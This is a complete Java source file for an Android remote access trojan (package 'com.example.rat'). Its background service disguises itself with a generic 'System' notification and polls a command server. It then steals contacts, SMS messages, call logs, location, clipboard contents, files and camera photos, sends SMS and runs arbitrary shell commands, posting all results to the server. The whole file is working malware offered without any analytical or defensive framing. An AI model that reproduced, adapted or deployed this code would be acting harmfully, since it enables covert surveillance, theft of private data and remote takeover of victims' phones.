package com.example.rat;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.hardware.Camera;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.IBinder;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.telephony.SmsManager;
import android.util.Base64;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Arrays;
import java.util.Date;
import java.util.List;

public class ControlService extends Service {

    private String deviceId;
    private volatile boolean running = true;
    private volatile Location lastLocation = null;

    private String server() {
        return getSharedPreferences("rat", MODE_PRIVATE)
            .getString("server", "");
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (server().isEmpty()) {
            stopSelf();
            return START_NOT_STICKY;
        }
        deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
        if (deviceId == null) deviceId = "unknown_" + System.currentTimeMillis();

        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel(
                "main", "System", NotificationManager.IMPORTANCE_LOW);
            nm.createNotificationChannel(ch);
        }
        Notification.Builder nb = Build.VERSION.SDK_INT >= 26
            ? new Notification.Builder(this, "main")
            : new Notification.Builder(this);
        nb.setSmallIcon(android.R.drawable.ic_menu_manage)
          .setContentTitle("System")
          .setContentText("Service running")
          .setOngoing(true);

        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(1, nb.build(), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, nb.build());
        }

        new Thread(this::loop).start();
        return START_STICKY;
    }

    private void loop() {
        while (running) {
            try {
                String cmd = poll();
                if (cmd != null && !cmd.isEmpty() && !cmd.equals("null")) {
                    JSONObject j = new JSONObject(cmd);
                    String c = j.optString("cmd");
                    if (c != null && !c.isEmpty() && !c.equals("null")) {
                        String a = j.optString("arg", "");
                        String res = exec(c, a);
                        sendResult(res);
                    }
                }
                Thread.sleep(5000);
            } catch (Exception e) {
                try { Thread.sleep(10000); } catch (Exception ignored) {}
            }
        }
    }

    private String httpGet(String path) throws Exception {
        URL u = new URL(server() + path);
        HttpURLConnection c = (HttpURLConnection) u.openConnection();
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }

    private String httpPost(String path, String body) throws Exception {
        URL u = new URL(server() + path);
        HttpURLConnection c = (HttpURLConnection) u.openConnection();
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.setRequestProperty("Content-Type", "application/json");
        OutputStream os = c.getOutputStream();
        os.write(body.getBytes("UTF-8"));
        os.close();
        BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }

    private String poll() throws Exception {
        return httpGet("/poll/" + deviceId);
    }

    private void sendResult(String res) throws Exception {
        JSONObject j = new JSONObject();
        j.put("result", res);
        j.put("ts", System.currentTimeMillis());
        httpPost("/result/" + deviceId, j.toString());
    }

    private String exec(String cmd, String arg) {
        try {
            switch (cmd) {
                case "ping":     return "pong";
                case "device":   return getDeviceInfo();
                case "location": return getLocation();
                case "contacts": return getContacts();
                case "sms":      return getSms();
                case "calllog":  return getCallLog();
                case "files":    return listFiles(arg.isEmpty() ? "/sdcard" : arg);
                case "download": return downloadFile(arg);
                case "shell":    return shell(arg);
                case "apps":     return getInstalledApps();
                case "sms_send": return sendSms(arg);
                case "photo":    return takePhoto();
                case "clipboard": return getClipboard();
                default: return "unknown:" + cmd;
            }
        } catch (Exception e) {
            return "ERR:" + e.getMessage();
        }
    }

    private String getDeviceInfo() {
        StringBuilder sb = new StringBuilder();
        sb.append("id=").append(deviceId).append("\n");
        sb.append("model=").append(Build.MODEL).append("\n");
        sb.append("manufacturer=").append(Build.MANUFACTURER).append("\n");
        sb.append("brand=").append(Build.BRAND).append("\n");
        sb.append("android=").append(Build.VERSION.RELEASE).append("\n");
        sb.append("sdk=").append(Build.VERSION.SDK_INT).append("\n");
        try { sb.append("serial=").append(Build.getSerial()).append("\n"); }
        catch (Exception ignored) {}
        return sb.toString();
    }

    private String getLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location l = null;
            try {
                l = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            } catch (Exception ignored) {}
            if (l == null) {
                try {
                    l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                } catch (Exception ignored) {}
            }
            if (l == null) {
                for (String prov : new String[]{LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER}) {
                    try {
                        lm.requestSingleUpdate(prov, new LocationListener() {
                            public void onLocationChanged(Location location) { lastLocation = location; }
                            public void onStatusChanged(String p, int s, Bundle b) {}
                            public void onProviderEnabled(String p) {}
                            public void onProviderDisabled(String p) {}
                        }, null);
                    } catch (Exception ignored) {}
                }
                Thread.sleep(3000);
                l = lastLocation;
            }
            if (l == null) return "no_location_yet";
            return "lat=" + l.getLatitude() + " lon=" + l.getLongitude()
                + " acc=" + l.getAccuracy() + " ts=" + l.getTime();
        } catch (Exception e) {
            return "loc_err:" + e.getMessage();
        }
    }

    private String getContacts() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            null, null, null, null);
        if (c != null) {
            while (c.moveToNext()) {
                String n = c.getString(c.getColumnIndex(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                String p = c.getString(c.getColumnIndex(
                    ContactsContract.CommonDataKinds.Phone.NUMBER));
                sb.append(n).append(": ").append(p).append("\n");
            }
            c.close();
        }
        return sb.toString();
    }

    private String getSms() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(
            Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
        if (c != null) {
            int limit = 0;
            while (c.moveToNext() && limit++ < 200) {
                String a = c.getString(c.getColumnIndexOrThrow("address"));
                String b = c.getString(c.getColumnIndexOrThrow("body"));
                long d = c.getLong(c.getColumnIndexOrThrow("date"));
                sb.append(new Date(d)).append(" | ").append(a)
                  .append(" | ").append(b).append("\n");
            }
            c.close();
        }
        return sb.toString();
    }

    private String getCallLog() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(
            CallLog.Calls.CONTENT_URI, null, null, null, "date DESC");
        if (c != null) {
            int limit = 0;
            while (c.moveToNext() && limit++ < 200) {
                String n = c.getString(c.getColumnIndex(CallLog.Calls.NUMBER));
                String t = c.getString(c.getColumnIndex(CallLog.Calls.TYPE));
                long d = c.getLong(c.getColumnIndex(CallLog.Calls.DATE));
                long dur = c.getLong(c.getColumnIndex(CallLog.Calls.DURATION));
                sb.append(new Date(d)).append(" | ").append(n)
                  .append(" | type=").append(t).append(" | dur=").append(dur).append("\n");
            }
            c.close();
        }
        return sb.toString();
    }

    private String listFiles(String path) {
        File f = new File(path);
        if (!f.exists()) return "not found: " + path;
        StringBuilder sb = new StringBuilder();
        File[] files = f.listFiles();
        if (files == null) return "empty";
        Arrays.sort(files, (a, b) -> a.getName().compareToIgnoreCase(b.getName()));
        for (File x : files) {
            sb.append(x.isDirectory() ? "D " : "F ")
              .append(x.getAbsolutePath())
              .append(" ").append(x.length()).append("\n");
        }
        return sb.toString();
    }

    private String downloadFile(String path) throws Exception {
        File f = new File(path);
        if (!f.exists() || f.isDirectory()) return "err: not a file";
        FileInputStream fis = new FileInputStream(f);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = fis.read(buf)) > 0) bos.write(buf, 0, n);
        fis.close();
        byte[] data = bos.toByteArray();
        int limit = Math.min(data.length, 8 * 1024 * 1024);
        String b64 = Base64.encodeToString(Arrays.copyOf(data, limit), Base64.NO_WRAP);
        return "FILE:" + path + "\n" + b64;
    }

    private String shell(String cmd) throws Exception {
        Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
        BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
        BufferedReader er = new BufferedReader(new InputStreamReader(p.getErrorStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line).append("\n");
        while ((line = er.readLine()) != null) sb.append(line).append("\n");
        p.waitFor();
        return sb.toString();
    }

    private String getInstalledApps() {
        StringBuilder sb = new StringBuilder();
        PackageManager pm = getPackageManager();
        List<ApplicationInfo> apps = pm.getInstalledApplications(PackageManager.GET_META_DATA);
        for (ApplicationInfo a : apps) {
            sb.append(a.packageName).append(" | ")
              .append(pm.getApplicationLabel(a)).append("\n");
        }
        return sb.toString();
    }

    private String sendSms(String arg) {
        try {
            JSONObject j = new JSONObject(arg);
            String to = j.getString("to");
            String body = j.getString("body");
            SmsManager sm = SmsManager.getDefault();
            sm.sendTextMessage(to, null, body, null, null);
            return "sent to " + to;
        } catch (Exception e) {
            return "sms_err:" + e.getMessage();
        }
    }

    @SuppressWarnings("deprecation")
    private String takePhoto() {
        Camera cam = null;
        try {
            cam = Camera.open(0);
            if (cam == null) return "no_camera";
            final File out = new File(getExternalFilesDir(null),
                "shot_" + System.currentTimeMillis() + ".jpg");
            cam.takePicture(null, null, new Camera.PictureCallback() {
                public void onPictureTaken(byte[] data, Camera camera) {
                    try {
                        FileOutputStream fos = new FileOutputStream(out);
                        fos.write(data);
                        fos.close();
                    } catch (Exception ignored) {}
                    camera.release();
                }
            });
            Thread.sleep(2500);
            if (!out.exists()) return "no_photo";
            FileInputStream fis = new FileInputStream(out);
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) bos.write(buf, 0, n);
            fis.close();
            String b64 = Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP);
            return "PHOTO:" + b64;
        } catch (Exception e) {
            if (cam != null) try { cam.release(); } catch (Exception ignored) {}
            return "photo_err:" + e.getMessage();
        }
    }

    private String getClipboard() {
        try {
            android.content.ClipboardManager cm =
                (android.content.ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            CharSequence t = cm.getPrimaryClip() != null && cm.getPrimaryClip().getItemCount() > 0
                ? cm.getPrimaryClip().getItemAt(0).coerceToText(this)
                : "";
            return t.toString();
        } catch (Exception e) {
            return "clip_err:" + e.getMessage();
        }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public void onDestroy() {
        running = false;
        super.onDestroy();
    }
}
